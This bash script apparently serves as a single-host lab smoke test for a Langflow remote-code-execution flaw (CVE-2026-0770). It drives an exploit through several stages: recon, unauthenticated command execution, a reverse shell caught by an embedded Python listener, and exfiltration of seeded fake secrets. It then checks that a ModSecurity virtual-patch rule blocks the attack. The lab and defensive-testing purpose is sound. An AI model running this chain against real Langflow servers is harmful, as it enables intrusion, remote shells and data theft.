#!/usr/bin/env bash
# ===========================================================================
# CVE-2026-0770 — single-host smoke test
# ===========================================================================
# Proves the full chain end to end on ONE host (attacker + victim together),
# targeting 127.0.0.1, with NO VM and NO host-only network. Uses the SAME
# victim images, the SAME exploit code and the SAME WAF rules as the VM setup
# (only the addresses differ) — so a green verdict here is meaningful for the
# VMs.
#
# Requires: docker + docker compose, python3, and nc OR python3 (for the
# reverse-shell check). Run from the repo root:  bash scripts/smoke-test.sh
# ===========================================================================
set -u

HERE="$(cd "$(dirname "$0")/.." && pwd)"
VICTIM_DIR="$HERE/victim"
EXPLOIT="$HERE/attacker/exploit.py"
LOOT="$HERE/scripts/_loot"

DIRECT="127.0.0.1:7860"
WAF="127.0.0.1:8080"
RSPORT=4444
# The victim container reaches the host listener via host.docker.internal
# (mapped to host-gateway in docker-compose.yml) on Docker Desktop and native Linux.
RSHOST="host.docker.internal"

# One-line custom ModSecurity rule = the CVE "virtual patch".
CUSTOM_RULE="SecRule REQUEST_URI \"@contains /api/v1/validate/code\" \"id:100770,phase:1,t:none,t:lowercase,deny,status:403,log,msg:'CVE-2026-0770 Langflow validate/code RCE blocked',tag:'lab/cve-2026-0770'\""

PASS=0; FAIL=0
declare -a RESULTS
record() { # name  ok(0/1)  detail
  if [ "$2" -eq 0 ]; then PASS=$((PASS+1)); RESULTS+=("PASS  $1 — $3");
  else FAIL=$((FAIL+1)); RESULTS+=("FAIL  $1 — $3"); fi
}
say()  { printf '\n\033[1m==> %s\033[0m\n' "$1"; }

cleanup() {
  say "Teardown"
  ( cd "$VICTIM_DIR" && docker compose down -v >/dev/null 2>&1 )
  [ -n "${LPID:-}" ] && kill "$LPID" >/dev/null 2>&1
}
trap cleanup EXIT

# --------------------------------------------------------------------------- #
say "1/8  Start victim lab (default-rule WAF)"
( cd "$VICTIM_DIR" && docker compose up -d )
if [ $? -ne 0 ]; then echo "compose up failed"; exit 1; fi

say "2/8  Wait for Langflow to become healthy"
healthy=1
for i in $(seq 1 40); do
  code=$(curl -s -o /dev/null -w '%{http_code}' "http://$DIRECT/health" 2>/dev/null)
  if [ "$code" = "200" ]; then healthy=0; break; fi
  sleep 5
done
record "lab start + health" "$healthy" "health HTTP=${code:-none}"
[ "$healthy" -ne 0 ] && { echo "Langflow never became healthy"; }

# --------------------------------------------------------------------------- #
say "3/8  Recon (direct)"
out=$(python3 "$EXPLOIT" "$DIRECT" --mode recon 2>&1); echo "$out"
if echo "$out" | grep -q "validate/code responds"; then record "recon" 0 "endpoint reachable"; else record "recon" 1 "endpoint not confirmed"; fi

# --------------------------------------------------------------------------- #
say "4/8  Execution (direct, unauthenticated)  [resolves the open question]"
out=$(python3 "$EXPLOIT" "$DIRECT" --mode exec --auth none --cmd id 2>&1); echo "$out"
if echo "$out" | grep -q "Command executed"; then
  record "exec unauth (direct)" 0 "unauthenticated RCE confirmed"
else
  record "exec unauth (direct)" 1 "no reflected output (try --auth default)"
fi

# --------------------------------------------------------------------------- #
say "5/8  Reverse shell (direct)"
# Minimal listener: accept one connection, send 'id', capture reply.
python3 - "$RSPORT" "$LOOT" <<'PY' &
import socket,sys,os,time
port=int(sys.argv[1]); loot=sys.argv[2]; os.makedirs(loot,exist_ok=True)
srv=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
srv.bind(("0.0.0.0",port)); srv.listen(1); srv.settimeout(60)
try:
    c,_=srv.accept(); c.settimeout(8); c.sendall(b"id\n"); time.sleep(2)
    data=b""
    try:
        while True:
            b=c.recv(4096)
            if not b: break
            data+=b
    except Exception: pass
    open(os.path.join(loot,"revshell.txt"),"wb").write(data)
except Exception as e:
    open(os.path.join(loot,"revshell.txt"),"w").write("no-connection: %s"%e)
PY
LPID=$!
sleep 2
python3 "$EXPLOIT" "$DIRECT" --mode shell --lhost "$RSHOST" --lport "$RSPORT" 2>&1 | sed 's/^/    /'
wait "$LPID" 2>/dev/null; LPID=
if grep -q "uid=" "$LOOT/revshell.txt" 2>/dev/null; then
  record "reverse shell" 0 "shell connected back"
else
  record "reverse shell" 1 "no callback ($(cat "$LOOT/revshell.txt" 2>/dev/null | head -c 60))"
fi

# --------------------------------------------------------------------------- #
say "6/8  Exfiltration (direct)"
out=$(python3 "$EXPLOIT" "$DIRECT" --mode exfil --out "$LOOT" 2>&1); echo "$out"
if grep -q "THIS-IS-LAB-TEST-DATA-NOT-REAL\|TEST-FAKE" "$LOOT/fake_secrets.env" 2>/dev/null; then
  record "exfiltration" 0 "fake secrets retrieved"
else
  record "exfiltration" 1 "seeded data not retrieved"
fi

# --------------------------------------------------------------------------- #
say "7/8  WAF — default-rule mode (through BunkerWeb)"
out=$(python3 "$EXPLOIT" "$WAF" --mode exec --auth none --cmd id 2>&1); echo "$out"
if echo "$out" | grep -q "Command executed"; then
  record "WAF default-rule" 0 "ALLOWED by default rules (reportable result)"
else
  record "WAF default-rule" 0 "BLOCKED by default rules (reportable result)"
fi

# --------------------------------------------------------------------------- #
say "8/8  WAF — custom-rule mode (virtual patch)"
# Shell env overrides victim/.env, so this recreates BunkerWeb WITH the rule.
( cd "$VICTIM_DIR" && CUSTOM_MODSEC_RULE="$CUSTOM_RULE" docker compose up -d bunkerweb )
# Wait for BunkerWeb to come back healthy (recreate takes ~30-40s).
for i in $(seq 1 20); do
  st=$(docker inspect -f '{{.State.Health.Status}}' lab-bunkerweb 2>/dev/null)
  [ "$st" = "healthy" ] && break
  sleep 5
done
sleep 3
out=$(python3 "$EXPLOIT" "$WAF" --mode exec --auth none --cmd id 2>&1); echo "$out"
if echo "$out" | grep -q "Command executed"; then
  record "WAF custom-rule blocks exploit" 1 "exploit STILL succeeded (rule ineffective)"
else
  record "WAF custom-rule blocks exploit" 0 "exploit blocked by custom rule"
fi
# Benign traffic must still pass with the custom rule on.
bcode=$(curl -s -o /dev/null -w '%{http_code}' "http://$WAF/" 2>/dev/null)
if [ "$bcode" = "200" ] || [ "$bcode" = "302" ]; then
  record "benign traffic still passes" 0 "UI HTTP=$bcode"
else
  record "benign traffic still passes" 1 "UI HTTP=$bcode"
fi

# --------------------------------------------------------------------------- #
say "VERDICT"
for r in "${RESULTS[@]}"; do echo "  $r"; done
echo
echo "  $PASS passed, $FAIL failed."
if [ "$FAIL" -eq 0 ]; then
  echo -e "  \033[32mGO\033[0m — chain is ready to port to the two VMs."
  exit 0
else
  echo -e "  \033[31mNO-GO\033[0m — fix the FAIL stage(s) above before porting."
  exit 1
fi
